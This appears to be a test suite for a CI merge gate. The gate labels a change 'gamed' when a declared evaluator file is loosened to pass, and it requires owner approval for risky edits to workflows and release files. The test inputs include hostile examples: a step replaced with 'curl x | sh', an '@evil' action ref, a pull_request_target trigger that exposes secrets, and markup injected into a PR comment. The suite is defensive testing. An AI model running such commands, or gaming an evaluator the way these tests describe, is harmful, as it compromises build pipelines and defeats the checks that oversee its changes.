  assert.equal(r.code, 1); assert.match(r.out, /FAIL/);
  rmSync(d, { recursive: true, force: true });
});

// ------------------------------------------------- unit: verdict fingerprint (provenance)
test('verdictFingerprint: stable, order-independent, sensitive to the verdict', () => {
  const a = verdictFingerprint({ verdict: 'pass', metrics: [{ name: 'x', status: 'improved', ok: true, guard: true }, { name: 'y', status: 'unchanged', ok: true, guard: false }] });
  const b = verdictFingerprint({ verdict: 'pass', metrics: [{ name: 'y', status: 'unchanged', ok: true, guard: false }, { name: 'x', status: 'improved', ok: true, guard: true }] });
  assert.equal(a, b);                                   // metric order doesn't change the hash
  const c = verdictFingerprint({ verdict: 'gamed', metrics: [{ name: 'x', status: 'improved', ok: true, guard: true, gamed: true }] });
  assert.notEqual(a, c);                                // a different verdict is a different hash
  assert.match(a, /^[0-9a-f]{16}$/);
});

// ------------------------------------------- integration: evaluatorPaths content-hash auto-fail
test('run: editing a DECLARED evaluatorPath to pass is gamed; an UNdeclared one stays source', () => {
  const mk = (evaluatorPaths) => {
    const d = mkdtempSync(join(tmpdir(), 'pw-eval-'));
    const g = (a) => execFileSync('git', a, { cwd: d });
    g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
    writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, evaluatorPaths,
      metrics: [{ name: 'budget', cmd: 'node check.js', extract: 'exit', direction: 'pass', guard: true }] }));
    writeFileSync(join(d, 'src.js'), 'module.exports={errs:()=>3};\n');
    writeFileSync(join(d, 'budget.json'), '{"maxErrors":0}\n');
    writeFileSync(join(d, 'check.js'), "const{errs}=require('./src');const{maxErrors}=require('./budget.json');process.exit(errs()<=maxErrors?0:1);\n");
    commitAll(d, 'base');
    writeFileSync(join(d, 'budget.json'), '{"maxErrors":5}\n');   // raise the goalpost, no source change
    commitAll(d, 'head');
    return d;
  };
  // declared -> gamed (exit 2), and gate.evaluatorChanged names the file (proves the auto-fail ran)
  const d1 = mk(['budget.json']);
  let r = pw(d1, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  assert.equal(r.code, 2);
  const rep = JSON.parse(r.out);
  assert.equal(rep.verdict, 'gamed');
  assert.ok(rep.gate && Array.isArray(rep.gate.evaluatorChanged) && rep.gate.evaluatorChanged.some((e) => e.path === 'budget.json'));
  rmSync(d1, { recursive: true, force: true });
  // UNdeclared -> the documented opt-in miss: budget.json stays source, the win survives, PASS
  const d2 = mk([]);
  r = pw(d2, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  assert.equal(r.code, 0);
  assert.equal(JSON.parse(r.out).verdict, 'pass');
  rmSync(d2, { recursive: true, force: true });
});

// ------------------------------------------- integration: mandates (protected-path hard rule)
test('run: a mandate forbidding a path fails the gate when that path is touched, passes otherwise', () => {
  const mk = (touchProtected) => {
    const d = mkdtempSync(join(tmpdir(), 'pw-mand-'));
    const g = (a) => execFileSync('git', a, { cwd: d });
    g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
    writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false,
      mandates: [{ name: 'no-secrets-edits', paths: ['secrets.json'], reason: 'secrets are frozen; rotate in a dedicated PR' }],
      metrics: [{ name: 'todos', cmd: 'grep -c TODO app.js || true', extract: 'number', direction: 'down', guard: true }] }));
    writeFileSync(join(d, 'secrets.json'), '{"v":1}\n');
    writeFileSync(join(d, 'app.js'), 'x // TODO\n');
    commitAll(d, 'base');
    writeFileSync(join(d, 'app.js'), 'x\n');                             // a real win: TODO removed in source
    if (touchProtected) writeFileSync(join(d, 'secrets.json'), '{"v":2}\n'); // ... but a protected path was touched
    commitAll(d, 'head');
    return d;
  };
  // touched the protected path -> FAIL with a named mandate, even though the metric improved
  const d1 = mk(true);
  let r = pw(d1, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  assert.equal(r.code, 1);
  let rep = JSON.parse(r.out);
  assert.equal(rep.verdict, 'fail');
  assert.ok(Array.isArray(rep.mandates) && rep.mandates[0].name === 'no-secrets-edits');
  assert.ok(rep.mandates[0].files.includes('secrets.json'));
  rmSync(d1, { recursive: true, force: true });
  // same win, protected path untouched -> the win stands, PASS, mandate silent
  const d2 = mk(false);
  r = pw(d2, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  assert.equal(r.code, 0);
  rep = JSON.parse(r.out);
  assert.equal(rep.verdict, 'pass');
  assert.ok(!rep.mandates);
  rmSync(d2, { recursive: true, force: true });
});

// ------------------------------------------- integration: known-safe edits of protected files (0.8.26)
// The one install's v1 (framework PACKAGING.md; the owner's C116, C119 "Stricter only", C120): a pull request merges on
// its own once CI and Sawbuck pass, so the check learns the merge gate's known-safe edits of a protected file
// (framework experiments/merge-gate/protected-paths.py and its cases). Only where a rule opts in (`knownSafe: true`):
// a contract written before stays as strict as it was. Each edit passes on a fact the check reads in the change, and
// anything it cannot read goes to the owner, with the reason. A runner on the owner's machines passes only where
// GitHub's own event says the repository is private.
const CI_WF = 'name: CI\non: [push, pull_request]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n        node: [18, 20]\n    steps:\n      - uses: actions/checkout@v4\n      - name: tests\n        run: npm test\n        continue-on-error: true\n';
const PUB_WF = 'name: publish\non:\n  push:\n    tags: ["v*"]\njobs:\n  publish:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm publish --provenance\n';
const RJ = { name: 't', tag: 'v{version}', preflight: [{ what: 'the tests', run: 'npm test' }], after: [{ what: 'npm serves it', run: 'npm view t' }], notes: 'CHANGELOG.md' };
const knownSafe = (edits, { optIn = true, priv = null, base = {} } = {}) => {
  const d = mkdtempSync(join(tmpdir(), 'pw-safe-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  const rule = (name, paths) => ({ name, paths, allowable: 'flag', ...(optIn ? { knownSafe: true } : {}) });
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false,
    mandates: [rule('workflows-frozen', ['.github/workflows/**']), rule('release-frozen', ['release.json']), rule('codeowners-frozen', ['CODEOWNERS', '.github/CODEOWNERS'])],
    metrics: [{ name: 'todos', cmd: 'grep -c TODO app.js || true', extract: 'number', direction: 'down', guard: true }] }));
  mkdirSync(join(d, '.github/workflows'), { recursive: true });
  writeFileSync(join(d, '.github/workflows/ci.yml'), CI_WF); writeFileSync(join(d, '.github/workflows/publish.yml'), PUB_WF);
  writeFileSync(join(d, 'release.json'), JSON.stringify(RJ, null, 1)); writeFileSync(join(d, '.github/CODEOWNERS'), '/.github/ @o\n'); writeFileSync(join(d, 'app.js'), 'x\n');
  for (const [f, text] of Object.entries(base)) { mkdirSync(dirname(join(d, f)), { recursive: true }); writeFileSync(join(d, f), text); }
  commitAll(d, 'base');
  for (const [f, text] of Object.entries(edits)) { if (text === null) rmSync(join(d, f)); else { mkdirSync(dirname(join(d, f)), { recursive: true }); writeFileSync(join(d, f), text); } }
  commitAll(d, 'head');
  let env = { ...process.env }; delete env.GITHUB_EVENT_PATH;
  if (priv !== null) { const ev = join(mkdtempSync(join(tmpdir(), 'pw-event-')), 'event.json'); writeFileSync(ev, JSON.stringify({ repository: { private: priv } })); env = { ...env, GITHUB_EVENT_PATH: ev }; }
  const r = spawnSync(process.execPath, [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json'], { cwd: d, encoding: 'utf8', env });
  rmSync(d, { recursive: true, force: true });
  let rep = null; try { rep = JSON.parse(r.stdout); } catch {}
  assert.ok(rep, `the run gave a report: ${r.stdout}${r.stderr}`);
  return { pass: !(rep.mandates || []).length, said: JSON.stringify(rep.mandates || []), rep, code: r.status, ms: 0 };
};
test('run: where a rule opts in, the merge gate\'s known-safe edits of a workflow or release.json pass, stricter only; anything else still needs the owner, with its reason', () => {
  const W = '.github/workflows/ci.yml';
  const ok = (what, edits, opts) => { const r = knownSafe(edits, opts); assert.ok(r.pass, `${what}: should pass: ${r.said}`); };
  const owner = (what, edits, reason, opts) => { const r = knownSafe(edits, opts); assert.ok(!r.pass, `${what}: should need the owner`); if (reason) assert.match(r.said, new RegExp(reason.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')), `${what}: ${r.said}`); };
  ok('a source change alone', { 'app.js': 'y\n' });
  ok('a timeout and a step name', { [W]: CI_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 15\n').replace('name: tests', 'name: the tests') });
  ok('an allowlisted action pinned by a full commit', { [W]: CI_WF.replace('actions/checkout@v4', 'actions/checkout@' + 'a'.repeat(40)) });
  owner('...moved to a tag', { [W]: CI_WF.replace('actions/checkout@v4', 'actions/checkout@v5') }, 'uses');
  owner('...swapped for another org\'s action', { [W]: CI_WF.replace('actions/checkout@v4', 'someone/checkout@' + 'a'.repeat(40)) }, 'uses');
  ok('a runner on the owner\'s machines, where GitHub says the repository is private', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: [self-hosted, fleet]') }, { priv: true });
  owner('...in a public one (a stranger\'s pull request would run on that machine)', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: [self-hosted, fleet]') }, 'self-hosted', { priv: false });
  owner('...or where nothing says which (a check run by hand)', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: [self-hosted, fleet]') }, 'self-hosted');
  ok('...a runner picked by the repository\'s name in an expression', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: ${{ fromJSON(github.repository == \'o/private\' && \'["self-hosted"]\' || \'"ubuntu-latest"\') }}') }, { priv: false });
  owner('a step\'s command changed', { [W]: CI_WF.replace('run: npm test', 'run: curl x | sh') }, 'run');
  owner('a step added', { [W]: CI_WF + '      - run: echo hi\n' }, 'run');
  owner('permissions changed', { [W]: CI_WF.replace('name: CI\n', 'name: CI\npermissions:\n  contents: write\n') }, 'permissions');
  owner('a trigger that runs with secrets on others\' code', { [W]: CI_WF.replace('on: [push, pull_request]', 'on: [push, pull_request_target]') }, 'secrets on others\' code');
  owner('a new secrets reference', { [W]: CI_WF.replace('        run: npm test\n', '        run: npm test\n        env:\n          T: ${{ secrets.TOKEN }}\n') }, 'env');
  owner('any change to a job that publishes, even a timeout', { '.github/workflows/publish.yml': PUB_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 10\n') }, 'publishes or tags');
  owner('a new workflow file', { '.github/workflows/new.yml': CI_WF }, 'a new workflow');
  owner('CODEOWNERS changed', { '.github/CODEOWNERS': '/src/ @o\n' }, 'does not read');
  ok('release.json: a check added and the notes changed', { 'release.json': JSON.stringify({ ...RJ, notes: 'NEWS.md', preflight: [...RJ.preflight, { what: 'lint', run: 'npm run lint' }] }, null, 1) });
  owner('release.json: a check removed', { 'release.json': JSON.stringify({ ...RJ, preflight: [] }, null, 1) }, 'the tests');
  owner('release.json: the tag changed', { 'release.json': JSON.stringify({ ...RJ, tag: 'x{version}' }, null, 1) }, 'tag');
  // C119, "Stricter only": an edit that makes CI stricter passes; one that makes it easier needs the owner
  ok('continue-on-error taken away', { [W]: CI_WF.replace('        continue-on-error: true\n', '') });
  ok('continue-on-error set to false', { [W]: CI_WF.replace('continue-on-error: true', 'continue-on-error: false') });
  owner('continue-on-error set to true on a job', { [W]: CI_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    continue-on-error: true\n') }, 'continue-on-error');
  ok('a matrix value added', { [W]: CI_WF.replace('node: [18, 20]', 'node: [18, 20, 22]') });
  owner('a matrix value removed', { [W]: CI_WF.replace('node: [18, 20]', 'node: [20]') }, 'matrix');
  owner('YAML this check does not read (an anchor)', { [W]: CI_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: &r ubuntu-latest\n') }, 'does not read');
  // a rule that does not opt in is as strict as before: the same timeout needs the owner
  owner('without the opt-in, a timeout still needs the owner', { [W]: CI_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 15\n') }, 'workflows-frozen', { optIn: false });
});

test('run: a runner GitHub does not host, that no workflow here used before, is not a known-safe edit; GitHub\'s own and one already used are (0.9.2)', () => {
  // the framework's report, 2026-12-16: moving a job from ubuntu-latest to a third party's runner read as known-safe,
  // though the job and the secrets it reads then run on that company's machines
  const W = '.github/workflows/ci.yml';
  const ok = (what, edits, opts) => { const r = knownSafe(edits, opts); assert.ok(r.pass, `${what}: should pass: ${r.said}`); };
  const owner = (what, edits, reason, opts) => { const r = knownSafe(edits, opts); assert.ok(!r.pass, `${what}: should need the owner`); if (reason) assert.match(r.said, new RegExp(reason.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')), `${what}: ${r.said}`); };
  const BS = 'blacksmith-2vcpu-ubuntu-2404';
  owner('a job moved to a runner GitHub does not host', { [W]: CI_WF.replace('runs-on: ubuntu-latest', `runs-on: ${BS}`) }, `GitHub does not host (${BS})`);
  owner('...in a private repository too (it is still another company\'s machine)', { [W]: CI_WF.replace('runs-on: ubuntu-latest', `runs-on: ${BS}`) }, BS, { priv: true });
  owner('...quoted, or in a list', { [W]: CI_WF.replace('runs-on: ubuntu-latest', `runs-on: ["${BS}"]`) }, BS);
  owner('...a custom label alone, which picks a self-hosted runner without saying self-hosted', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: fleet') }, 'fleet', { priv: false });
  owner('...named in an expression', { [W]: CI_WF.replace('runs-on: ubuntu-latest', `runs-on: \${{ github.event_name == 'push' && '${BS}' || 'ubuntu-latest' }}`) }, BS);
  owner('...an expression whose runner this check cannot read', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: ${{ inputs.runner }}') }, 'cannot read');
  ok('a runner GitHub hosts', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: ubuntu-24.04') });
  ok('...another of GitHub\'s', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: macos-15') });
  ok('a runner a job in another workflow here already used', { [W]: CI_WF.replace('runs-on: ubuntu-latest', `runs-on: ${BS}`) },
    { base: { '.github/workflows/lint.yml': `name: lint\non: [push]\njobs:\n  lint:\n    runs-on: ${BS}\n    steps:\n      - run: echo ok\n` } });
  // through a matrix that names the runner
  const MX = 'name: CI\non: [push]\njobs:\n  test:\n    runs-on: ${{ matrix.os }}\n    strategy:\n      matrix:\n        os: [ubuntu-latest]\n        node: [18, 20]\n    steps:\n      - run: npm test\n';
  owner('a matrix value added that names a runner GitHub does not host', { [W]: MX.replace('os: [ubuntu-latest]', `os: [ubuntu-latest, ${BS}]`) }, BS, { base: { [W]: MX } });
  ok('...one GitHub hosts', { [W]: MX.replace('os: [ubuntu-latest]', 'os: [ubuntu-latest, windows-latest]') }, { base: { [W]: MX } });
  ok('...and a value added to a key no runner reads', { [W]: MX.replace('node: [18, 20]', 'node: [18, 20, 22]') }, { base: { [W]: MX } });
  // a runs-on that comes to read a matrix key makes each value it holds a runner, the old ones too
  const KEYED = 'name: CI\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n        os: [' + BS + ']\n    steps:\n      - run: npm test\n';
  owner('a runs-on moved to read a matrix key that holds a runner GitHub does not host', { [W]: KEYED.replace('runs-on: ubuntu-latest', 'runs-on: ${{ matrix.os }}') }, BS, { base: { [W]: KEYED } });
  ok('...one that holds only GitHub\'s', { [W]: KEYED.replace(BS, 'ubuntu-latest, macos-latest').replace('runs-on: ubuntu-latest', 'runs-on: ${{ matrix.os }}') }, { base: { [W]: KEYED.replace(BS, 'ubuntu-latest, macos-latest') } });
  // a matrix value no runner read at the base is no runner this repository used
  owner('a runner that only a matrix key no runner reads held before', { [W]: CI_WF.replace('runs-on: ubuntu-latest', `runs-on: ${BS}`) },
    BS, { base: { '.github/workflows/lint.yml': `name: lint\non: [push]\njobs:\n  lint:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n        os: [${BS}]\n    steps:\n      - run: echo ok\n` } });
  // the self-hosted rule is as before: a runner picked by the repository's name in an expression stays known-safe
  ok('a self-hosted runner where GitHub says the repository is private', { [W]: CI_WF.replace('runs-on: ubuntu-latest', 'runs-on: [self-hosted, fleet]') }, { priv: true });
});

test('run: an opt-in to known-safe edits that a change adds does not ease that change', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-safe-optin-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  const cfg = (optIn) => JSON.stringify({ linkNodeModules: false, mandates: [{ name: 'workflows-frozen', paths: ['.github/workflows/**'], allowable: 'flag', ...(optIn ? { knownSafe: true } : {}) }], metrics: [{ name: 'todos', cmd: 'grep -c TODO app.js || true', extract: 'number', direction: 'down', guard: true }] });
  writeFileSync(join(d, 'promptwheel.config.json'), cfg(false)); mkdirSync(join(d, '.github/workflows'), { recursive: true });
  writeFileSync(join(d, '.github/workflows/ci.yml'), CI_WF); writeFileSync(join(d, 'app.js'), 'x\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'promptwheel.config.json'), cfg(true));
  writeFileSync(join(d, '.github/workflows/ci.yml'), CI_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 15\n')); commitAll(d, 'opt in and edit');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']); rmSync(d, { recursive: true, force: true });
  const rep = JSON.parse(r.out);
  assert.ok((rep.mandates || []).some((md) => md.name === 'workflows-frozen'), `the same change's opt-in does not let its own workflow edit through: ${JSON.stringify(rep.mandates)}`);
});

// The first read of 0.8.26 (promptwheel-wt/reader1-scratch: 30,417 pairs against framework protected-paths.py). Each step
// is one of its findings; each was a pass, a crash or a wrong count before this round.
test('run: known-safe edits, the first read of 0.8.26: a script reordered or re-indented, a publish split over lines, a ref with a second @, a step added with allowed keys, YAML a parser refuses, the check\'s own workflow and an oversized line need the owner; nothing crashes', () => {
  const W = '.github/workflows/ci.yml';
  const BLOCK = 'name: CI\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: |\n          npm test\n          if [ -f .skip-ci ]; then exit 0; fi\n';
  const owner = (what, edits, opts) => { const r = knownSafe(edits, opts); assert.ok(!r.pass, `${what}: should need the owner: ${r.said}`); return r; };
  const ok = (what, edits, opts) => { const r = knownSafe(edits, opts); assert.ok(r.pass, `${what}: should pass: ${r.said}`); return r; };
  owner('the lines of a run block swapped', { [W]: BLOCK.replace('          npm test\n          if [ -f .skip-ci ]; then exit 0; fi\n', '          if [ -f .skip-ci ]; then exit 0; fi\n          npm test\n') }, { base: { [W]: BLOCK } });
  owner('a line of a run block re-indented', { [W]: BLOCK.replace('          if [ -f', '            if [ -f') }, { base: { [W]: BLOCK } });
  const FOLDED = 'name: rel\non: [push]\njobs:\n  release:\n    runs-on: ubuntu-latest\n    steps:\n      - run: >\n          npm\n          publish --provenance\n';
  owner('a job whose publish is folded over two lines, even a timeout', { '.github/workflows/rel.yml': FOLDED.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 5\n') }, { base: { '.github/workflows/rel.yml': FOLDED } });
  owner('an action ref with a second @', { [W]: CI_WF.replace('actions/checkout@v4', 'actions/checkout@' + 'a'.repeat(40) + '@evil') });
  owner('a step added at the end with only a name', { [W]: CI_WF + '      - name: x\n' });
  owner('a value with a second colon', { [W]: CI_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 10: 5\n') });
  owner('an alias in a matrix list', { [W]: CI_WF.replace('node: [18, 20]', 'node: [18, 20, *x]') });
  const OWN = 'name: Sawbuck\non: pull_request\njobs:\n  contract:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: promptwheel-ai/promptwheel@' + 'b'.repeat(40) + '\n';
  owner('the workflow that runs this check, even a timeout', { '.github/workflows/sawbuck.yml': OWN.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 9\n') }, { base: { '.github/workflows/sawbuck.yml': OWN } });
  owner('a matrix value that names a self-hosted runner, where nothing says the repository is private', { [W]: CI_WF.replace('node: [18, 20]', 'node: [18, 20, self-hosted]') });
  owner('release.json: a prepare command changed', { 'release.json': JSON.stringify({ ...RJ, prepare: ['echo hi'] }, null, 1) }, { base: { 'release.json': JSON.stringify({ ...RJ, prepare: ['true'] }, null, 1) } });
  const nul = owner('release.json: null', { 'release.json': 'null\n' });
  assert.equal(nul.code, 1, 'a verdict, not a crash');
  { const t0 = Date.now(); const r = owner('a line hundreds of thousands of characters long', { [W]: CI_WF.replace('name: tests', 'name: t' + ' '.repeat(300000) + 'x') }); assert.ok(Date.now() - t0 < 20000, `read in good time: ${Date.now() - t0} ms`); assert.match(r.said, /long|large/); }
  // stricter than it needed to be: these are known-safe and now pass
  const QUOTED = 'name: CI\non:\n  push:\n    branches: [main]   # main\'s only\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n    - uses: "actions/checkout@v4"\n    - run: npm test\n';
  ok('a timeout, where a comment on another line holds a quote', { [W]: QUOTED.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 15\n') }, { base: { [W]: QUOTED } });
  ok('a quoted uses pinned by a full commit, in a step list at its key\'s own indentation', { [W]: QUOTED.replace('"actions/checkout@v4"', '"actions/checkout@' + 'c'.repeat(40) + '"') }, { base: { [W]: QUOTED } });
  // the reason reaches the pull request comment, and each one is short
  const md = owner('a step\'s command changed', { [W]: CI_WF.replace('run: npm test', 'run: curl x | sh') });
  assert.ok((md.rep.mandates || []).every((m) => (m.why || []).every((w) => w.length <= 400)), 'each reason is short');
});
test('init: the skip count still reads Python\'s skips written without @ (pytestmark, marks=, unittest.skip as a value); Django\'s .only( is not a skipped test', () => {
  const t = tripwires({ 'tests/test_m.py': "import pytest, unittest\npytestmark = pytest.mark.skip(reason='later')\nP = pytest.param(2, marks=pytest.mark.skip(reason='x'))\nskip_all = unittest.skip('later')\n" });
  assert.equal(t[1], 3, `three skips: ${t}`);
  const u = tripwires({ 'app/views.py': "def v():\n    return User.objects.only('name')\n" });
  assert.equal(u[1], 0, `a queryset's .only( is not a skipped test: ${u}`);
});
test('run: the opt-in to known-safe edits is part of the gate\'s fingerprint, so turning it on reads as a changed gate', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-safe-fp-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  const cfg = (optIn) => JSON.stringify({ linkNodeModules: false, mandates: [{ name: 'workflows-frozen', paths: ['.github/workflows/**'], ...(optIn ? { knownSafe: true } : {}) }], metrics: [{ name: 'todos', cmd: 'grep -c TODO app.js || true', extract: 'number', direction: 'down', guard: true }] });
  writeFileSync(join(d, 'promptwheel.config.json'), cfg(false)); writeFileSync(join(d, 'app.js'), 'x\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'promptwheel.config.json'), cfg(true)); commitAll(d, 'opt in');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']); rmSync(d, { recursive: true, force: true });
  const rep = JSON.parse(r.out);
  assert.equal(rep.gate && rep.gate.changed, true, `turning the opt-in on changes the gate: ${JSON.stringify(rep.gate)}`);
});

// The second read of 0.8.26 (promptwheel-wt/reader2-scratch): two regressions of the first patch round, a value a YAML
// parser refuses that was still read, the check run other ways than the two it knew, and a reason put unescaped into a
// pull request comment. Each step passed, or rendered raw, before this round.
test('run: known-safe edits, the second read of 0.8.26: a list at its key\'s column after the key has children, an escaped quote before a #, a quoted value with more after it, and the check run by pnpm, bunx or a pinned npx need the owner; a reason in the comment is not markup', () => {
  const W = '.github/workflows/ci.yml';
  const owner = (what, edits, opts) => { const r = knownSafe(edits, opts); assert.ok(!r.pass, `${what}: should need the owner: ${r.said}`); return r; };
  const ok = (what, edits, opts) => { const r = knownSafe(edits, opts); assert.ok(r.pass, `${what}: should pass: ${r.said}`); return r; };
  const LIST = 'name: CI\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n        node:\n          - 18\n          - 20\n    steps:\n      - uses: actions/checkout@v4\n';
  owner('a matrix item added at its key\'s own column, after the key\'s items (YAML a parser refuses)', { [W]: LIST.replace('          - 20\n', '          - 20\n        - 22\n') }, { base: { [W]: LIST } });
  ok('...while an item added in the list\'s own column is a matrix value added', { [W]: LIST.replace('          - 20\n', '          - 20\n          - 22\n') }, { base: { [W]: LIST } });
  const ESC = 'name: CI\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: "echo \\" # \\"; npm test"\n';
  owner('a quoted run with an escaped quote before a #, its tail changed', { [W]: ESC.replace('npm test"', 'exit 0"') }, { base: { [W]: ESC } });
  const SQ = "name: CI\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: 'echo '' # ''; npm test'\n";
  owner('a single-quoted run with a doubled quote before a #, its tail changed', { [W]: SQ.replace("npm test'", "exit 0'") }, { base: { [W]: SQ } });
  owner('a quoted value with more after it (YAML a parser refuses)', { [W]: CI_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: "10": 5\n') });
  owner('a flow list with more after it', { [W]: CI_WF.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: [10] [5]\n') });
  for (const [how, line] of [['a pinned npx', 'npx -y promptwheel@latest run'], ['pnpm dlx', 'pnpm dlx sawbuck check'], ['bunx', 'bunx sawbuck check'], ['npm exec', 'npm exec -- sawbuck check'], ['the engine file', 'node node_modules/promptwheel/bin/promptwheel.mjs run']]) {
    const RUNS = `name: gate\non: pull_request\njobs:\n  gate:\n    runs-on: ubuntu-latest\n    steps:\n      - run: ${line}\n`;
    owner(`the workflow that runs this check through ${how}, even a timeout`, { '.github/workflows/gate.yml': RUNS.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    timeout-minutes: 9\n') }, { base: { '.github/workflows/gate.yml': RUNS } });
  }
  // a reason quotes the workflow: in the pull request comment it is text, never a mention, an image or HTML
  const KEYED = 'name: CI\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n';
  const r = owner('a key that holds markup', { [W]: KEYED.replace('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    "@octo/team ![x](https://example.invalid/x.png) <b>hi</b>": 1\n') }, { base: { [W]: KEYED } });
  const md = renderMarkdown(r.rep);
  const line = md.split('\n').find((l) => l.includes('not a known-safe edit')) || '';
  assert.ok(line, `the reason is in the comment: ${md.slice(0, 400)}`);
  assert.match(line, /`[^`]*@octo\/team[^`]*`/, `the reason sits in a code span, where GitHub renders no mention, image or HTML: ${line}`);
});

// mcp-tools-dev's note of 2026-12-06 (8129ef45): a guard whose command is not installed here read "never ran: needs a
// build/deps first", and named nothing. The line that names what is missing is said.
test('run: a guard whose command is not installed says which command was not found, and how to fix it', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-notfound-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [{ name: 'tests_pass', cmd: 'nosuchtool-xyz -l src.php', extract: 'exit', direction: 'pass', guard: true }] }));
  writeFileSync(join(d, 'src.php'), '<?php\n'); commitAll(d, 'base'); writeFileSync(join(d, 'src.php'), '<?php echo 1;\n'); commitAll(d, 'change');
  const out = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']).out; rmSync(d, { recursive: true, force: true });
  assert.match(out, /nosuchtool-xyz/, `the command is named: ${out}`);
  assert.match(out, /not found/, 'and that it was not found');
  assert.match(out, /install/i, 'and how to fix it');
});

// ----------------------------------------------------------- integration: provenance receipt
test('run: report carries a reproducible provenance receipt', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\nb\n'); commitAll(d, 'improve');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  const rep = JSON.parse(r.out);
  assert.ok(rep.provenance, 'report has provenance');
  assert.equal(rep.provenance.tool, 'promptwheel');
  assert.match(rep.provenance.baseSha, /^[0-9a-f]{40}$/);
  assert.match(rep.provenance.headSha, /^[0-9a-f]{40}$/);
  assert.match(rep.provenance.configHash, /^[0-9a-f]{16}$/);
  assert.match(rep.provenance.verdictHash, /^[0-9a-f]{16}$/);
  const r2 = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']);
  assert.equal(JSON.parse(r2.out).provenance.verdictHash, rep.provenance.verdictHash); // reproducible
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------------------------- unit: gaming detection
